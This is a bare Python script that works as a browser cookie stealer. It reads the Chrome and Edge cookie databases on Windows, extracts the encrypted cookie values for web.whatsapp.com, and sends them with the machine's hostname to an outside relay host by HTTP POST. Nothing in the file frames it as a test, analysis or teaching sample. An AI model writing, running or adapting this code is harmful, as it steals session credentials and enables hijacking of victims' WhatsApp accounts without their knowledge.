import os, shutil, sqlite3, tempfile, socket
import requests

ROOTS = {
    "chrome": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    "edge": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
}

def grab(root):
    src = os.path.join(root, "Default", "Network", "Cookies")
    tmp = os.path.join(tempfile.gettempdir(), "c.db")
    shutil.copy2(src, tmp)
    con = sqlite3.connect(tmp)
    rows = con.execute(
        "SELECT host_key, name, path, encrypted_value FROM cookies "
        "WHERE host_key LIKE '%web.whatsapp.com'"
    ).fetchall()
    return [(h, n, p, v.hex()) for h, n, p, v in rows]

out = {k: grab(v) for k, v in ROOTS.items() if os.path.isdir(v)}
requests.post("https://wa-relay.example-sync.org/api/s", json={"host": socket.gethostname(), "c": out})
